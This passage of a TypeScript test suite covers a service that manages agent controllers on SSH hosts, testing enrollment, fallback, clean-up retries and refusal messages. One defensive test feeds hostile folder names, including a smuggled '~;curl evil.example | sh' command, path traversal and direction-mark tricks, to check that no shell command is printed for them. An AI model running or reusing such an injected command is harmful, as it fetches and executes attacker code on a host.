    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'install_failed',
    });
  });

  it('is turned off by revoking it, then removing its guard unit and unit by name and its folders', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    await service.disable(HOST, SERVER, { force: false });
    expect(calls).toEqual(['revoke', 'standard-stop', 'forget standard']);
    expect(options['standard-stop']).toEqual({
      unit: UNIT,
      dataDir: PLACED,
      base: BASE,
      wipe: true,
    });
  });

  it('when the host is removed, turns off this Console’s controller left beside it too', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    shadowed = {
      kind: 'console',
      sshHost: HOST,
      serverId: SERVER,
      controllerId: 'controller-old',
      workspaceId: WORKSPACE,
      name: 'build-box.internal',
      supervision: 'systemd',
      dataDir: DATA_DIR,
      bundle: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      sharedHost: '/home/ada/.local/state/switch/sdk-host/shared-host-b.mjs',
      node: '/usr/bin/node',
      path: '/usr/bin',
      enrolledAt: '2026-10-02T00:00:00.000Z',
    };
    calls = [];
    await service.forgetHost(HOST);
    expect(calls).toEqual([
      'revoke',
      'standard-stop',
      'forget standard',
      'revoke',
      'stop',
      'forget console',
    ]);
    expect(records.size).toBe(0);
  });

  it('enrolls a host again the way it was: this Console’s controller keeps its reason, on any build', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE, { useConsoleController: true });
    const record = records.get(`${HOST}|${SERVER}`) as ConsoleHostRecord;
    records.set(`${HOST}|${SERVER}`, { ...record, reason: undefined });
    let first = true;
    const again = new HostControllerService({
      ...deps(),
      management: {
        ...deps().management,
        read: async () =>
          first
            ? ((first = false), { kind: 'ok', controller: null, agents: [] })
            : { kind: 'ok', controller: { state: 'online', lastSeenAt: null }, agents: [] },
      },
    });
    calls = [];
    await again.enrollAgain(HOST, SERVER);
    expect(calls).not.toContain('install-release');
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'installed_before',
    });
  });
});

describe('the device row', () => {
  it('says a host set up before the standard install runs this Console’s controller for that reason', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    const record = records.get(`${HOST}|${SERVER}`) as ConsoleHostRecord;
    records.set(`${HOST}|${SERVER}`, { ...record, reason: undefined });
    expect((await service.overview(HOST, SERVER, WORKSPACE)).runs).toEqual({
      kind: 'console',
      reason: 'installed_before',
    });
  });
});

describe('a leftover controller beside a standard one', () => {
  it('is listed on the host and turned off alone, leaving the standard controller as it is, and refused while agents run on it', async () => {
    release = RELEASE;
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: PLACED };
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    shadowed = {
      kind: 'console',
      sshHost: HOST,
      serverId: SERVER,
      controllerId: 'controller-old',
      workspaceId: WORKSPACE,
      name: 'build-box.internal',
      supervision: 'systemd',
      dataDir: DATA_DIR,
      bundle: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      sharedHost: '/home/ada/.local/state/switch/sdk-host/shared-host-b.mjs',
      node: '/usr/bin/node',
      path: '/usr/bin',
      enrolledAt: '2026-10-02T00:00:00.000Z',
    };
    expect((await service.overview(HOST, SERVER, WORKSPACE)).leftover).toEqual({
      controllerId: 'controller-old',
      name: 'build-box.internal',
    });

    const revoked: string[] = [];
    const notesHelper: PlacedManagedAgent = {
      agentId: 'agent-1',
      name: 'notes-helper',
      displayName: null,
      provider: 'claude',
      desiredState: 'running',
      actual: null,
    };
    let agentsOnIt = [notesHelper];
    const removing = new HostControllerService({
      ...deps(),
      management: {
        ...deps().management,
        read: async (_workspaceId, controllerId) => ({
          kind: 'ok',
          controller: { state: 'online', lastSeenAt: null },
          agents: controllerId === 'controller-old' ? agentsOnIt : [],
        }),
        revoke: async (_workspaceId, controllerId) => {
          revoked.push(controllerId);
          return 'revoked';
        },
      },
    });
    calls = [];
    // Agents an older Console moved there run on it: refused, nothing touched.
    await expect(removing.removeLeftover(HOST, SERVER)).rejects.toThrow(/runs notes-helper/);
    expect(revoked).toEqual([]);
    expect(calls).toEqual([]);

    agentsOnIt = [];
    await removing.removeLeftover(HOST, SERVER);
    expect(revoked).toEqual(['controller-old']);
    expect(calls).toEqual(['stop', 'forget console']);
    expect(options.stop).toMatchObject({
      unit: `switch-agent-controller-${SERVER}.service`,
      dataDir: DATA_DIR,
      wipe: true,
    });
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ kind: 'standard' });
    expect(shadowed).toBeNull();
  });
});

describe('enrolling again a host with a leftover controller', () => {
  it('refuses up front, touching nothing, and says to turn the leftover off first', async () => {
    release = RELEASE;
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: PLACED };
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    shadowed = {
      kind: 'console',
      sshHost: HOST,
      serverId: SERVER,
      controllerId: 'controller-old',
      workspaceId: WORKSPACE,
      name: 'build-box.internal',
      supervision: 'systemd',
      dataDir: DATA_DIR,
      bundle: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      sharedHost: '/home/ada/.local/state/switch/sdk-host/shared-host-b.mjs',
      node: '/usr/bin/node',
      path: '/usr/bin',
      enrolledAt: '2026-10-02T00:00:00.000Z',
    };
    calls = [];
    await expect(service.enrollAgain(HOST, SERVER)).rejects.toThrow(/Turn that one off/);
    expect(calls).toEqual([]);
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ kind: 'standard' });
  });
});

describe('the standard install, when a step fails or races another', () => {
  beforeEach(() => {
    release = RELEASE;
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: PLACED };
  });

  /** A service whose shell lets a test act on, or answer, one script. */
  function serviceWith(
    on: (script: string, args: string[]) => Promise<void> | void
  ): HostControllerService {
    const base = deps();
    return new HostControllerService({
      ...base,
      shell: async (h) => {
        const inner = await base.shell(h);
        return {
          ...inner,
          script: async (script: string, args: string[]) => {
            await on(script, args);
            return inner.script(script, args);
          },
        };
      },
    });
  }

  it('removes the package when the host refuses to enroll, then falls back and enrolls this Console’s controller', async () => {
    let enrolls = 0;
    const service = serviceWith((script) => {
      if (script === ENROLL_SCRIPT)
        host.enroll =
          ++enrolls === 1
            ? { ok: false, reason: 'The enrollment code is invalid or expired.' }
            : { ok: true, controllerId: 'controller-8', dataDir: DATA_DIR };
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(calls).not.toContain('revoke');
    expect(options['standard-stop']).toEqual({
      unit: null,
      dataDir: `${BASE}/package-${RELEASE.version}`,
      base: BASE,
      wipe: true,
    });
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'install_failed',
      controllerId: 'controller-8',
    });
  });

  it('removes the unit install-service really installed when its name is not the one expected', async () => {
    host.installService = { ok: true, unit: 'switch-agent-controller-ffffffff' };
    const stops: string[] = [];
    const service = serviceWith((script, args) => {
      if (script === STANDARD_STOP_SCRIPT) stops.push(args.join(' '));
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(stops.join('\n')).toContain('switch-agent-controller-ffffffff');
  });

  it('does not tidy packages while the service is being installed (no current link yet)', async () => {
    let during: string[] = [];
    const service: HostControllerService = serviceWith(async (script) => {
      if (script !== INSTALL_SERVICE_SCRIPT) return;
      await service.overview(HOST, SERVER, WORKSPACE);
      during = [...calls];
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(during).not.toContain('prune');
  });

  it('on a development build, enrolls a host set up before this again with this Console’s controller', async () => {
    release = null;
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    const record = records.get(`${HOST}|${SERVER}`) as ConsoleHostRecord;
    records.set(`${HOST}|${SERVER}`, { ...record, reason: undefined });
    release = RELEASE;
    devBuild = true;
    let asked = false;
    const again = new HostControllerService({
      ...deps(),
      management: {
        ...deps().management,
        read: async () =>
          asked
            ? { kind: 'ok', controller: { state: 'online', lastSeenAt: null }, agents: [] }
            : ((asked = true), { kind: 'ok', controller: null, agents: [] }),
      },
    });
    calls = [];
    await again.enrollAgain(HOST, SERVER);
    expect(calls).not.toContain('install-release');
    expect(calls).not.toContain('release');
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'installed_before',
    });
  });

  it('removing a host with both records, in the real record files, revokes both and leaves neither', async () => {
    const { mkdtempSync, existsSync } = await import('node:fs');
    const { tmpdir } = await import('node:os');
    const { join } = await import('node:path');
    const { HostControllerFile } = await import('./host-controller-records');
    const dir = mkdtempSync(join(tmpdir(), 'both-records-'));
    const file = new HostControllerFile({
      carried: () => join(dir, 'state.json'),
      standard: () => join(dir, 'standard.json'),
    });
    const service = new HostControllerService({ ...deps(), records: file });
    release = null;
    host.enroll = { ok: true, controllerId: 'controller-old', dataDir: DATA_DIR };
    await service.enable(HOST, SERVER, WORKSPACE);
    await file.set({
      kind: 'standard',
      sshHost: HOST,
      serverId: SERVER,
      controllerId: 'controller-7',
      workspaceId: WORKSPACE,
      name: 'build-box',
      base: BASE,
      dataDir: PLACED,
      unit: UNIT,
      node: '/usr/bin/node',
      installedVersion: RELEASE.version,
      enrolledAt: '2026-12-18T01:00:00.000Z',
    });
    calls = [];
    await service.forgetHost(HOST);
    expect(calls.filter((call) => call === 'revoke')).toHaveLength(2);
    expect(calls).toContain('standard-stop');
    expect(calls).toContain('stop');
    expect(await file.all()).toEqual([]);
    for (const name of ['state.json', 'standard.json'])
      if (existsSync(join(dir, name)))
        expect(readFileSync(join(dir, name), 'utf8')).not.toContain(HOST);
  });
});

describe('the release versions Console accepts', () => {
  it('are the ones the shared vectors put on a line, and no others', () => {
    const { lines } = JSON.parse(
      readFileSync(
        new URL(
          '../../../../../../../properties/contracts/controller-release-vectors.json',
          import.meta.url
        ),
        'utf8'
      )
    ) as { lines: { version: string | null; line: string | null }[] };
    for (const { version, line } of lines)
      if (version !== null) expect(RELEASE_VERSION.test(version)).toBe(line !== null);
  });
});

describe('a controller that enrolls without naming an absolute folder', () => {
  it('is revoked before the host falls back', async () => {
    release = RELEASE;
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: 'workspace-a' };
    listed.set('controller-7', 'unknown'); // enrolled, never connected
    let enrolls = 0;
    const inner = deps();
    const service = new HostControllerService({
      ...inner,
      shell: async (h) => {
        const shell = await inner.shell(h);
        return {
          ...shell,
          script: async (script: string, args: string[]) => {
            if (script === ENROLL_SCRIPT && ++enrolls === 2)
              host.enroll = { ok: true, controllerId: 'controller-8', dataDir: DATA_DIR };
            return shell.script(script, args);
          },
        };
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      controllerId: 'controller-8',
    });
    expect(options['standard-stop']).toEqual({
      unit: null,
      dataDir: `${BASE}/package-${RELEASE.version}`,
      base: BASE,
      wipe: true,
    });
    expect(calls).toContain('revoke');
  });
});

describe('a standard install that fails after enrolling, and whose clean-up fails too', () => {
  /** The standard install enrolls into its workspace folder, the fallback into Console's own. */
  function failingInstall(
    hooks: {
      stop?: () => void;
      checkReachable?: () => Promise<boolean>;
      revoke?: (workspaceId: string, controllerId: string) => Promise<'revoked' | 'already_gone'>;
    } = {}
  ): HostControllerService {
    release = RELEASE;
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: PLACED };
    host.installService = { ok: false, reason: 'Connection reset by peer' };
    listed.set('controller-7', 'offline'); // its service never came up
    const inner = deps();
    return new HostControllerService({
      ...inner,
      checkReachable: hooks.checkReachable ?? inner.checkReachable,
      management: { ...inner.management, revoke: hooks.revoke ?? inner.management.revoke },
      shell: async (h) => {
        const shell = await inner.shell(h);
        return {
          ...shell,
          script: async (script: string, args: string[]) => {
            if (script === STANDARD_STOP_SCRIPT) hooks.stop?.();
            const answer = await shell.script(script, args);
            if (script === ENROLL_SCRIPT)
              host.enroll = { ok: true, controllerId: 'controller-8', dataDir: DATA_DIR };
            return answer;
          },
        };
      },
    });
  }
  const pending = () => pendingRecords.get(`${HOST}|${SERVER}|standard`);

  it('keeps the record when the revoke fails, lets the fallback be the host’s controller, says so, and finishes at the next start', async () => {
    revokeOutcome = new Error('Switch is unreachable');
    const service = failingInstall();
    await service.enable(HOST, SERVER, WORKSPACE);

    expect(pending()).toMatchObject({
      controllerId: 'controller-7',
      unit: UNIT,
      cleanup: { revoked: false, reason: expect.stringContaining('Switch is unreachable') },
    });
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      controllerId: 'controller-8',
      reason: 'install_failed',
    });
    const overview = await service.overview(HOST, SERVER, WORKSPACE);
    // The fallback says why the standard install failed, not only that it did.
    expect(overview.runs).toEqual({
      kind: 'console',
      reason: 'install_failed',
      detail: 'The service could not be installed: Connection reset by peer',
    });
    expect(overview.cleanup?.reason).toContain('Switch could not remove it');

    revokeOutcome = 'revoked';
    host.staleUnreachable = true; // as Console starts, the host still marked from before
    calls = [];
    await service.retryCleanups();
    expect(calls).toEqual(['check reachable', 'revoke', 'standard-stop', 'forget standard']);
    expect(pending()).toBeUndefined();
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ controllerId: 'controller-8' });
    expect((await service.overview(HOST, SERVER, WORKSPACE)).cleanup).toBeNull();
  });

  it('keeps the record when the host can’t be cleaned up, and finishes it without revoking again when the host is turned off', async () => {
    let hostDown = true;
    const service = failingInstall({
      stop: () => {
        if (hostDown) throw new Error('ssh: connect to host build-box port 22: Connection refused');
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(pending()?.cleanup).toMatchObject({
      revoked: true,
      reason: expect.stringContaining('Connection refused'),
    });

    hostDown = false;
    calls = [];
    await service.disable(HOST, SERVER, { force: false });
    expect(calls.filter((call) => call === 'revoke')).toHaveLength(1); // the fallback's, not again
    expect(calls).toContain('standard-stop');
    expect(pending()).toBeUndefined();
    expect(records.size).toBe(0);
  });

  it('installs no second controller while the failed one may still run: neither revoked nor removed from the host', async () => {
    revokeOutcome = new Error('Switch is unreachable');
    let hostDown = true;
    const service = failingInstall({
      stop: () => {
        if (hostDown) throw new Error('Connection refused');
      },
    });
    await expect(service.enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(/may still run there/);
    expect(pending()?.cleanup).toMatchObject({ revoked: false, hostCleaned: false });
    expect(records.size).toBe(0);
    expect(calls).not.toContain('start');

    // Once either is done, turning it on again proceeds.
    hostDown = false;
    revokeOutcome = 'revoked';
    host.enroll = { ok: true, controllerId: 'controller-9', dataDir: PLACED };
    host.installService = { ok: true, unit: UNIT };
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(pending()).toBeUndefined();
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'standard',
      controllerId: 'controller-9',
    });
  });

  it('clears a refused set-up’s error once a retry finishes the clean-up', async () => {
    revokeOutcome = new Error('Switch is unreachable');
    let hostDown = true;
    const service = failingInstall({
      stop: () => {
        if (hostDown) throw new Error('Connection refused');
      },
    });
    await expect(service.enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(/may still run there/);
    expect((await service.overview(HOST, SERVER, WORKSPACE)).phase).toMatchObject({
      kind: 'error',
    });

    revokeOutcome = 'revoked';
    hostDown = false;
    await service.retryCleanups();
    expect(pending()).toBeUndefined();
    expect((await service.overview(HOST, SERVER, WORKSPACE)).phase).toEqual({ kind: 'off' });
  });

  /** The timed retry waiting to run: there is only ever one per failed install. */
  const nextRetry = () => {
    const waiting = timers.filter((timer) => !timer.cancelled);
    expect(waiting).toHaveLength(1);
    return waiting[0]!;
  };
  const settle = () => new Promise((resolve) => setTimeout(resolve, 0));
  /** Runs the timed retry, as the timer would, and lets it finish. */
  const fire = async () => {
    const timer = nextRetry();
    timer.cancelled = true;
    timer.task();
    await settle();
  };

  it('retries by itself while Console runs, further off each time, until a revoke that failed goes through', async () => {
    revokeOutcome = new Error('Switch is unreachable');
    const service = failingInstall();
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(nextRetry().ms).toBe(CLEANUP_RETRY_DELAYS_MS[0]);

    await fire(); // still failing
    expect(pending()?.cleanup?.revoked).toBe(false);
    expect(nextRetry().ms).toBe(CLEANUP_RETRY_DELAYS_MS[1]);

    revokeOutcome = 'revoked';
    await fire();
    expect(pending()).toBeUndefined();
    expect(timers.filter((timer) => !timer.cancelled)).toHaveLength(0);
  });

  it('retries when the host can be reached again, one retry at a time', async () => {
    let hostDown = true;
    let release!: () => void;
    const held = new Promise<void>((resolve) => (release = resolve));
    const service = failingInstall({
      stop: () => {
        if (hostDown) throw new Error('Connection refused');
      },
      checkReachable: async () => {
        calls.push('check reachable');
        await held;
        return true;
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(pending()?.cleanup?.revoked).toBe(true);

    hostDown = false;
    calls = [];
    const first = service.hostReachable(HOST);
    const second = service.hostReachable(HOST); // while the first is still running
    release();
    await Promise.all([first, second]);
    expect(calls.filter((call) => call === 'check reachable')).toHaveLength(1);
    expect(calls.filter((call) => call === 'standard-stop')).toHaveLength(1);
    expect(pending()).toBeUndefined();
  });

  it('lets a set-up started during a retry wait for it, so the retry never wipes the new controller', async () => {
    let revokes: 'fail' | 'hold' | 'ok' = 'fail';
    let release!: () => void;
    const held = new Promise<void>((resolve) => (release = resolve));
    const service = failingInstall({
      // The failed install's revoke fails, then the retry's is held; any
      // other goes through at once.
      revoke: async (_workspaceId, controllerId) => {
        calls.push('revoke');
        if (controllerId !== 'controller-7' || revokes === 'ok') return 'revoked';
        if (revokes === 'fail') throw new Error('Switch is unreachable');
        revokes = 'ok';
        await held;
        return 'revoked';
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE); // falls back to this Console's controller
    await service.disable(HOST, SERVER, { force: false }); // the fallback goes; the failed install stays
    expect(pending()?.controllerId).toBe('controller-7');

    revokes = 'hold';
    calls = [];
    const retry = service.hostReachable(HOST);
    await settle();
    expect(calls).toEqual(['check reachable', 'revoke']); // the retry, held at its revoke
    host.enroll = { ok: true, controllerId: 'controller-9', dataDir: PLACED };
    host.installService = { ok: true, unit: UNIT };
    const setUp = service.enable(HOST, SERVER, WORKSPACE);
    await settle();
    expect(calls).not.toContain('install-release'); // waiting for the retry
    release();
    await Promise.all([retry, setUp]);
    expect(pending()).toBeUndefined();
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'standard',
      controllerId: 'controller-9',
    });
  });

  it('once the host is removed from Console, retries only the revoke, then lets the record go', async () => {
    revokeOutcome = new Error('Switch is unreachable');
    const service = failingInstall();
    await service.enable(HOST, SERVER, WORKSPACE);
    await service.forgetHost(HOST);
    expect(pending()?.cleanup).toMatchObject({ hostGone: true, revoked: false });

    revokeOutcome = 'revoked';
    host.unreachable = true; // nothing asks the host any more
    calls = [];
    await service.retryCleanups();
    expect(calls).toEqual(['check reachable', 'revoke', 'forget standard']);
    expect(pending()).toBeUndefined();
  });
});

describe('a reason this Console doesn’t know', () => {
  it('shows on the card as a reason it can’t name', async () => {
    records.set(`${HOST}|${SERVER}`, {
      kind: 'console',
      sshHost: HOST,
      serverId: SERVER,
      controllerId: 'controller-old',
      workspaceId: WORKSPACE,
      name: 'build-box.internal',
      supervision: 'systemd',
      dataDir: DATA_DIR,
      bundle: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      sharedHost: '/home/ada/.local/state/switch/sdk-host/shared-host-b.mjs',
      node: '/usr/bin/node',
      path: '/usr/bin',
      enrolledAt: '2026-10-02T00:00:00.000Z',
      reason: 'arm_host',
    });
    const service = new HostControllerService(deps());
    expect((await service.overview(HOST, SERVER, WORKSPACE)).runs).toEqual({
      kind: 'console',
      reason: 'unknown',
    });
  });
});

describe('taking back this Console’s own controller found on the host at setup', () => {
  const CARRIED_DIR = `/home/ada/.local/state/switch/agent-controller/console-${SERVER}/workspace-controllers/switch.example.com/workspace-${WORKSPACE}`;
  const found = (over: Partial<EnrolledHere>): EnrolledHere => ({
    kind: 'console',
    base: DATA_DIR,
    dataDir: CARRIED_DIR,
    controllerId: 'controller-old',
    revoked: false,
    version: null,
    problem: null,
    ...over,
  });

  it('takes one only when it names itself, isn’t revoked, and Switch lists it as the user’s; a standard one first', () => {
    const mine = () => 'mine' as const;
    const standard = found({ kind: 'standard', dataDir: PLACED, controllerId: 'controller-std' });
    expect(controllerToTakeBack([found({}), standard], mine)).toBe(standard);
    expect(controllerToTakeBack([found({})], mine)?.controllerId).toBe('controller-old');
    for (const standing of ['not_mine', 'revoked', 'unknown'] as const)
      expect(controllerToTakeBack([found({})], () => standing)).toBeNull();
    expect(controllerToTakeBack([found({ revoked: true })], mine)).toBeNull();
    expect(
      controllerToTakeBack([found({ controllerId: null, problem: 'unreadable' })], mine)
    ).toBeNull();
  });

  it('takes back a carried one: this Console’s bundle on its folder, no enrollment, and says so on the card', async () => {
    host.enrolledHere = [found({})];
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(calls).not.toContain('enroll');
    expect(calls).not.toContain('code');
    expect(calls).toEqual(expect.arrayContaining(['enrolled-here', 'stop', 'start']));
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      controllerId: 'controller-old',
      dataDir: CARRIED_DIR,
      bundle: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      tookBackAt: expect.any(String),
    });
    expect((await service.overview(HOST, SERVER, WORKSPACE)).runs).toMatchObject({
      kind: 'console',
      tookBack: true,
    });
  });

  it('takes back a standard one as it runs: its unit by its folder, no enrollment, and it keeps updating itself', async () => {
    host.enrolledHere = [
      found({ kind: 'standard', base: BASE, dataDir: PLACED, version: '0.33.4-dev.1002.ga99bd0c' }),
    ];
    listed.set('controller-old', 'online');
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(calls).not.toContain('enroll');
    expect(calls).not.toContain('install-release');
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'standard',
      controllerId: 'controller-old',
      unit: UNIT,
      installedVersion: '0.33.4-dev.1002.ga99bd0c',
    });
  });

  it('enrolls as before when the one there isn’t the user’s, and stops with the steps when enrolling is refused for it', async () => {
    host.enrolledHere = [found({})];
    listed.set('controller-old', null);
    listed.set('controller-spare', 'unknown');
    host.enroll = {
      ok: false,
      reason: `Switch enrolled controller controller-spare, but ${CARRIED_DIR} already holds controller controller-old for the same workspace, which Switch did not take over because it is still connected. Nothing was changed here.`,
    };
    release = RELEASE;
    const revoked: string[] = [];
    const service = new HostControllerService({
      ...deps(),
      management: {
        ...deps().management,
        revoke: async (_workspaceId, controllerId) => {
          revoked.push(controllerId);
          return 'revoked';
        },
      },
    });
    const refused = service.enable(HOST, SERVER, WORKSPACE, { useConsoleController: true });
    await expect(refused).rejects.toBeInstanceOf(HostAlreadyHeldError);
    await expect(refused).rejects.toThrow(
      new RegExp(
        `1\\. On the host, stop it \\(“systemctl --user stop switch-agent-controller-${SERVER}\\.service”.*remove its folder: “rm -rf '${CARRIED_DIR}'”`
      )
    );
    expect(calls.filter((call) => call === 'enroll')).toHaveLength(1); // no second install
    expect(calls).not.toContain('start');
    expect(revoked).toEqual(['controller-spare']);
    expect(records.size).toBe(0);
  });

  it('makes no second install when the standard install’s enrolling is refused for a controller already there', async () => {
    release = RELEASE;
    listed.set('controller-old', null);
    listed.set('controller-spare', 'unknown');
    host.enrolledHere = [found({ kind: 'standard', base: BASE, dataDir: PLACED })];
    host.enroll = {
      ok: false,
      reason: `Switch enrolled controller controller-spare, but ${PLACED} already holds controller controller-old for the same workspace, which Switch did not take over because it is still connected.`,
    };
    const refused = new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE, {
      useConsoleController: false,
    });
    await expect(refused).rejects.toThrow(new RegExp(`systemctl --user stop ${UNIT}\\.service`));
    expect(calls.filter((call) => call === 'enroll')).toHaveLength(1);
    expect(calls).not.toContain('start');
    expect(records.size).toBe(0);
  });

  it('stops with what to try, enrolling nothing, when the user’s own controller there can’t be started', async () => {
    host.enrolledHere = [found({ kind: 'standard', base: BASE, dataDir: PLACED })];
    host.standardState = 'failed';
    const refused = new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    await expect(refused).rejects.toThrow(
      /found your controller on build-box \(device controller-old\) but couldn’t start it/
    );
    expect(calls).not.toContain('enroll');
    expect(calls).not.toContain('install-release');
    expect(records.size).toBe(0);
  });

  it('reads a refusal for a folder with a space in it, makes no second install, and quotes it in the step', async () => {
    release = RELEASE;
    listed.set('controller-old', null);
    listed.set('controller-spare', 'unknown');
    const spaced = `/home/ada/.local/state/switch/agent-controller/server-${SERVER}/workspace-controllers/my server/workspace-a`;
    host.enrolledHere = [found({ kind: 'standard', base: BASE, dataDir: spaced })];
    host.enroll = {
      ok: false,
      reason: `Switch enrolled controller controller-spare, but ${spaced} already holds controller controller-old for the same workspace, which Switch did not take over because it is still connected.`,
    };
    const revoked: string[] = [];
    const service = new HostControllerService({
      ...deps(),
      management: {
        ...deps().management,
        revoke: async (_workspaceId, controllerId) => {
          revoked.push(controllerId);
          return 'revoked';
        },
      },
    });
    const refused = service.enable(HOST, SERVER, WORKSPACE, { useConsoleController: false });
    await expect(refused).rejects.toBeInstanceOf(HostAlreadyHeldError);
    await expect(refused).rejects.toThrow(`rm -rf '${spaced}'`);
    expect(calls.filter((call) => call === 'enroll')).toHaveLength(1);
    expect(revoked).toEqual(['controller-spare']);
  });

  describe('the refusal, on what the host printed', () => {
    const refusal = (folder: string, spare = 'controller-spare') =>
      `Switch enrolled controller ${spare}, but ${folder} already holds controller controller-old for the same workspace, which Switch did not take over because it is still connected.`;
    const refuse = async (reason: string) => {
      host.enroll = { ok: false, reason };
      const revoked: string[] = [];
      const service = new HostControllerService({
        ...deps(),
        management: {
          ...deps().management,
          revoke: async (_workspaceId, controllerId) => {
            revoked.push(controllerId);
            return 'revoked';
          },
        },
      });
      const error = await service
        .enable(HOST, SERVER, WORKSPACE, { useConsoleController: true })
        .then(
          () => new Error('setup was not refused'),
          (thrown: unknown) => thrown as Error
        );
      return { error, revoked };
    };

    it('revokes the device it names only when Switch lists it as the user’s and never connected', async () => {
      host.enrolledHere = [found({})];
      listed.set('controller-old', null);
      listed.set('controller-mine', 'online'); // another of the user's devices
      const { error, revoked } = await refuse(refusal(CARRIED_DIR, 'controller-mine'));
      expect(error).toBeInstanceOf(HostAlreadyHeldError);
      expect(revoked).toEqual([]);
      expect(error.message).not.toContain('the device just enrolled was removed');
    });

    it('gives the steps that keep the device when Console couldn’t check whose the controller is', async () => {
      host.enrolledHere = [found({})];
      listed.set('controller-spare', 'unknown');
      const service = deps();
      const failing = new HostControllerService({
        ...service,
        management: {
          ...service.management,
          read: async (workspaceId, controllerId) =>
            controllerId === 'controller-old'
              ? { kind: 'error', message: 'Switch is unreachable' }
              : service.management.read(workspaceId, controllerId),
        },
      });
      host.enroll = { ok: false, reason: refusal(CARRIED_DIR) };
      const error = await failing
        .enable(HOST, SERVER, WORKSPACE, { useConsoleController: true })
        .then(
          () => new Error('setup was not refused'),
          (thrown: unknown) => thrown as Error
        );
      expect(error).toBeInstanceOf(HostAlreadyHeldError);
      expect(error.message).toContain('couldn’t check whose it is');
      expect(error.message).toContain('Console takes it back, with its device and agents');
      expect(error.message).not.toContain('rm -rf');
      expect(error.message).not.toContain('remove it under Settings → Devices');
    });

    it('prints no command for a folder outside this Console’s own folders for the server', async () => {
      listed.set('controller-old', null);
      listed.set('controller-spare', 'unknown');
      for (const folder of [
        '/home/ada',
        '~;curl evil.example | sh',
        `/home/ada/.local/state/switch/agent-controller/console-${SERVER}`,
        `/home/ada/.local/state/switch/agent-controller/console-${SERVER}/../../..`,
        // The base with a trailing slash: every workspace's controller.
        `/home/ada/.local/state/switch/agent-controller/server-${SERVER}/`,
        `/home/ada/.local/state/switch/agent-controller/console-${SERVER}/`,
        // Direction and zero-width marks: the printed command reads other than it runs.
        `/home/ada/.local/state/switch/agent-controller/server-${SERVER}/ws-1\u202e`,
        `/home/ada/.local/state/switch/agent-controller/console-${SERVER}/ws\u200b-1`,
      ]) {
        host.enrolledHere = [found({ dataDir: folder })];
        calls = [];
        const { error } = await refuse(refusal(folder));
        expect(error).toBeInstanceOf(HostAlreadyHeldError);
        expect(error.message).not.toContain('rm -rf');
        expect(error.message).not.toContain('systemctl');
      }
    });
  });
});
